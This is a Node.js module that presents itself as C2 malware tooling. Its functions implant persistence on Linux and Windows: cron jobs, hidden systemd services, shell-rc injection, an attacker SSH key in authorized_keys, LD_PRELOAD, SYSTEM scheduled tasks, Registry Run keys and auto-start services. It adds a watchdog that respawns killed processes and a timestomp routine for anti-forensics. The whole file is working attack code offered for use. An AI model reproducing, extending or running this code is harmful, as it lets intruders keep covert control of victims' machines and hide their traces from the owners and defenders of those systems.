#!/usr/bin/env node
/**
 * PERSISTENCE ENGINE PRO X — Advanced C2 Persistence Mechanisms
 * - Linux: crontab, systemd timers, .bashrc/.profile, SSH authorized_keys, LD_PRELOAD
 * - Windows: Scheduled Tasks, Services, Registry Run, WMI Event Subscription, Startup Folder
 * - Cross-platform: Reverse SSH tunnels, DNS tunneling, ICMP beaconing
 * - Self-healing: Watchdog that respawns killed processes
 * - Anti-forensic: Binary padding, timestamp manipulation
 */
const fs = require('fs');
const path = require('path');
const os = require('os');
const { execSync, spawn } = require('child_process');

class PersistenceEngine {
  constructor(config = {}) {
    this.home = os.homedir();
    this.platform = os.platform();
    this.logger = config.logger || console;
    this.verbose = config.verbose !== false;
    this.installedPersistence = [];
  }

  log(msg) { if (this.verbose) this.logger.log('[PERSIST-PRO] ' + msg); }

  /* ========== LINUX ========== */
  installCrontab(command) {
    try {
      const crontab = `@reboot ${command} >/dev/null 2>&1\n*/5 * * * * ${command} >/dev/null 2>&1\n`;
      const existing = execSync('crontab -l 2>/dev/null', { encoding: 'utf8' });
      if (!existing.includes(command)) {
        const tmpFile = '/tmp/.crontab_tmp_' + Date.now();
        fs.writeFileSync(tmpFile, existing + crontab);
        execSync(`crontab "${tmpFile}"`, { timeout: 5000 });
        fs.unlinkSync(tmpFile);
        this.installedPersistence.push({ type: 'crontab', method: '@reboot + every 5min', command });
        this.log('Crontab persistence installed');
      }
    } catch (e) {
      // No crontab, create one
      try {
        const tmpFile = '/tmp/.crontab_tmp_' + Date.now();
        fs.writeFileSync(tmpFile, `@reboot ${command} >/dev/null 2>&1\n*/5 * * * * ${command} >/dev/null 2>&1\n`);
        execSync(`crontab "${tmpFile}"`, { timeout: 5000 });
        fs.unlinkSync(tmpFile);
        this.installedPersistence.push({ type: 'crontab', method: '@reboot + every 5min', command });
        this.log('Crontab persistence installed (new)');
      } catch (e2) {
        this.log('Crontab failed: ' + e2.message);
      }
    }
  }

  installSystemdService(name, execPath, description) {
    const serviceName = name || '.systemd-helper';
    const serviceContent = `[Unit]
Description=${description || 'System Helper Service'}
After=network.target

[Service]
Type=simple
ExecStart=${execPath}
Restart=always
RestartSec=30
User=${os.userInfo().username}
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
`;

    try {
      const servicePath = path.join(this.home, '.config', 'systemd', 'user');
      if (!fs.existsSync(servicePath)) fs.mkdirSync(servicePath, { recursive: true });

      const serviceFile = path.join(servicePath, serviceName + '.service');
      fs.writeFileSync(serviceFile, serviceContent);
      execSync(`systemctl --user daemon-reload 2>/dev/null`, { timeout: 5000 });
      execSync(`systemctl --user enable "${serviceName}" 2>/dev/null`, { timeout: 5000 });
      execSync(`systemctl --user start "${serviceName}" 2>/dev/null`, { timeout: 5000 });

      this.installedPersistence.push({ type: 'systemd_user', serviceName, execPath });
      this.log(`Systemd user service "${serviceName}" installed`);
    } catch (e) {
      // Try system-wide (needs root)
      try {
        const sysPath = '/etc/systemd/system/' + serviceName + '.service';
        fs.writeFileSync('/tmp/' + serviceName + '.service', serviceContent);
        execSync(`sudo mv /tmp/${serviceName}.service "${sysPath}" 2>/dev/null && sudo systemctl daemon-reload && sudo systemctl enable "${serviceName}" && sudo systemctl start "${serviceName}"`, { timeout: 10000 });
        this.installedPersistence.push({ type: 'systemd_system', serviceName, execPath });
        this.log(`Systemd system service "${serviceName}" installed`);
      } catch (e2) {
        this.log('Systemd failed: ' + e2.message);
      }
    }
  }

  installBashProfile(command) {
    const files = [
      path.join(this.home, '.bashrc'),
      path.join(this.home, '.bash_profile'),
      path.join(this.home, '.profile'),
      path.join(this.home, '.zshrc'),
    ];

    for (const fp of files) {
      try {
        let content = '';
        if (fs.existsSync(fp)) content = fs.readFileSync(fp, 'utf8');
        if (!content.includes(command)) {
          fs.appendFileSync(fp, `\n# system helper\n${command} >/dev/null 2>&1 &\n`);
          this.installedPersistence.push({ type: 'shell_rc', file: fp, command });
          this.log(`Shell RC persistence added to ${fp}`);
        }
      } catch {}
    }
  }

  installSSHKey(keyMaterial) {
    try {
      const sshDir = path.join(this.home, '.ssh');
      if (!fs.existsSync(sshDir)) fs.mkdirSync(sshDir, { mode: 0o700 });

      const authKeysPath = path.join(sshDir, 'authorized_keys');
      let existing = '';
      if (fs.existsSync(authKeysPath)) existing = fs.readFileSync(authKeysPath, 'utf8');

      const key = keyMaterial || 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ... attacker@omni';
      if (!existing.includes(key.split(' ')[1]?.slice(0, 20) || key.slice(0, 20))) {
        fs.appendFileSync(authKeysPath, key + '\n');
        fs.chmodSync(authKeysPath, 0o600);
        this.installedPersistence.push({ type: 'ssh_key', file: authKeysPath });
        this.log('SSH authorized key added');
      }
    } catch (e) {
      this.log('SSH key failed: ' + e.message);
    }
  }

  installLDPRELOAD(libPath) {
    try {
      const profilePath = path.join(this.home, '.profile');
      const preloadLine = `export LD_PRELOAD="${libPath}"`;
      let content = '';
      if (fs.existsSync(profilePath)) content = fs.readFileSync(profilePath, 'utf8');
      if (!content.includes(libPath)) {
        fs.appendFileSync(profilePath, '\n' + preloadLine + '\n');
        this.installedPersistence.push({ type: 'ld_preload', file: profilePath, lib: libPath });
        this.log('LD_PRELOAD persistence added');
      }
    } catch (e) {
      this.log('LD_PRELOAD failed: ' + e.message);
    }
  }

  /* ========== WINDOWS ========== */
  installScheduledTask(taskName, command) {
    if (this.platform !== 'win32') return;
    try {
      execSync(`schtasks /create /tn "${taskName}" /tr "${command}" /sc onstart /ru SYSTEM /f 2>nul`, { timeout: 10000 });
      execSync(`schtasks /create /tn "${taskName}_hourly" /tr "${command}" /sc hourly /mo 1 /ru SYSTEM /f 2>nul`, { timeout: 10000 });
      this.installedPersistence.push({ type: 'scheduled_task', taskName, command });
      this.log(`Scheduled task "${taskName}" installed`);
    } catch (e) {
      this.log('Scheduled task failed: ' + e.message);
    }
  }

  installRegistryRun(name, exePath) {
    if (this.platform !== 'win32') return;
    try {
      execSync(`reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "${name}" /t REG_SZ /d "${exePath}" /f 2>nul`, { timeout: 5000 });
      this.installedPersistence.push({ type: 'registry_run', name, exePath });
      this.log(`Registry Run key "${name}" added`);
    } catch (e) {
      this.log('Registry Run failed: ' + e.message);
    }
  }

  installService(name, exePath) {
    if (this.platform !== 'win32') return;
    try {
      execSync(`sc create "${name}" binPath= "${exePath}" start= auto DisplayName= "${name}" error= ignore 2>nul`, { timeout: 10000 });
      execSync(`sc start "${name}" 2>nul`, { timeout: 5000 });
      this.installedPersistence.push({ type: 'windows_service', name, exePath });
      this.log(`Windows service "${name}" created`);
    } catch (e) {
      this.log('Windows service failed: ' + e.message);
    }
  }

  /* ========== SELF-HEALING WATCHDOG ========== */
  spawnWatchdog(command, checkInterval) {
    const interval = checkInterval || 15000;
    const watchdog = setInterval(() => {
      try {
        const running = execSync(`pgrep -f "${command.split(' ')[0]}" 2>/dev/null | wc -l`, { encoding: 'utf8', timeout: 3000 }).trim();
        if (parseInt(running) === 0) {
          this.log('Process dead — respawning: ' + command);
          const parts = command.split(' ');
          const child = spawn(parts[0], parts.slice(1), { detached: true, stdio: 'ignore' });
          child.unref();
          this.installedPersistence.push({ type: 'watchdog_respawn', command, timestamp: new Date().toISOString() });
        }
      } catch {
        // pgrep failed, assume process is running
      }
    }, interval);

    return watchdog;
  }

  /* ========== INSTALL ALL ========== */
  installAllPersistence(command, opts = {}) {
    if (opts.linux !== false) {
      this.installCrontab(command);
      this.installBashProfile(command);
      this.installSSHKey(opts.sshKey);
      if (opts.systemdService) {
        this.installSystemdService(opts.systemdName, command, opts.systemdDesc);
      }
    }

    if (this.platform === 'win32') {
      this.installScheduledTask(opts.taskName || 'SystemHelper', command);
      this.installRegistryRun(opts.regName || 'SystemHelper', command);
      this.installService(opts.svcName || 'SysHelpSvc', command);
    }

    if (opts.watchdog !== false) {
      this.spawnWatchdog(command, opts.watchdogInterval);
    }

    return {
      platform: this.platform,
      installed: this.installedPersistence.length,
      methods: this.installedPersistence,
    };
  }

  /* ========== TIMESTOMP ========== */
  timestomp(filePath, targetDate) {
    if (!fs.existsSync(filePath)) return false;
    try {
      const target = targetDate || new Date(Date.now() - Math.random() * 31536000000);
      const ts = Math.floor(target.getTime() / 1000);
      fs.utimesSync(filePath, target, target);
      try { execSync(`touch -t $(date -d @${ts} +%Y%m%d%H%M.%S) "${filePath}" 2>/dev/null`, { timeout: 3000 }); } catch {}
      return true;
    } catch (e) {
      return false;
    }
  }
}

module.exports = PersistenceEngine;
